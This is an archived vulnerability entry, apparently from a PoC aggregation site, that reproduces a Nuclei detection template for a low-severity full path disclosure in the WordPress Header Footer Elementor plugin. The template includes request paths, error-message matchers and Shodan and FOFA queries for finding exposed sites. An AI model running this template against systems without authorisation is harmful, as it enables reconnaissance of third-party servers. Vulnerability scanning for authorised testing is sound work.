---
title: 'wp-header-footer-elementor-fpd: WordPress Header Footer Elementor - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: brainstormforce
product: WordPress Header Footer Elementor
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-header-footer-elementor-fpd.yaml
biupoc_url: https://poc.biu.life/ti/LDhKL4Jf0ZFpcG6W_vhJkxuNkNNnz97N1go0JCB12viFnjrzdTJp8sibcEb8v5aunpr8T_Wqy5j0CSWlV9Zn-mPpTXNXT3oOxbCe6cq7_WO4-Dy6eMG1vkgojUXp-F9f4Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-header-footer-elementor-fpd.yaml
---

# wp-header-footer-elementor-fpd: WordPress Header Footer Elementor - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LDhKL4Jf0ZFpcG6W_vhJkxuNkNNnz97N1go0JCB12viFnjrzdTJp8sibcEb8v5aunpr8T_Wqy5j0CSWlV9Zn-mPpTXNXT3oOxbCe6cq7_WO4-Dy6eMG1vkgojUXp-F9f4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Header Footer Elementor
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

WordPress Header Footer Elementor plugin (also known as Ultimate Addons for Elementor - Lite) contains PHP files that lack proper ABSPATH protection, allowing direct access that reveals sensitive server path information via PHP error messages.

## PoC

```yaml
id: wp-header-footer-elementor-fpd

info:
  name: WordPress Header Footer Elementor - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Header Footer Elementor plugin (also known as Ultimate Addons for Elementor - Lite) contains PHP files that lack proper ABSPATH protection, allowing direct access that reveals sensitive server path information via PHP error messages.
  reference:
    - https://wordpress.org/plugins/header-footer-elementor/
  metadata:
    verified: true
    max-request: 3
    vendor: brainstormforce
    product: header-footer-elementor
    framework: wordpress
    shodan-query: html:"wp-content/plugins/header-footer-elementor/"
    publicwww-query: "/wp-content/plugins/header-footer-elementor/"
    fofa-query: body="/wp-content/plugins/header-footer-elementor/"
  tags: wp,wordpress,wp-plugin,fpd,header-footer-elementor,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/header-footer-elementor/inc/widgets-manager/widgets/navigation-menu/navigation-menu.php"
      - "{{BaseURL}}/wp-content/plugins/header-footer-elementor/inc/widgets-manager/widgets/copyright/copyright.php"
      - "{{BaseURL}}/wp-content/plugins/header-footer-elementor/inc/widgets-manager/class-widgets-loader.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'contains(body, "header-footer-elementor")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 4b0a00483046022100e7e2356d1cdb42fcbd716ba7be152e993d0e679b93ffcbf2464fab3edf1d1d05022100c051d24ce1b21b8622d19eb751c048cf3ec157d57363327e6909cd473c80099e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-header-footer-elementor-fpd-wordpress-header-footer-elementor-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-header-footer-elementor-fpd-wordpress-header-footer-elementor-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-header-footer-elementor-fpd.yaml
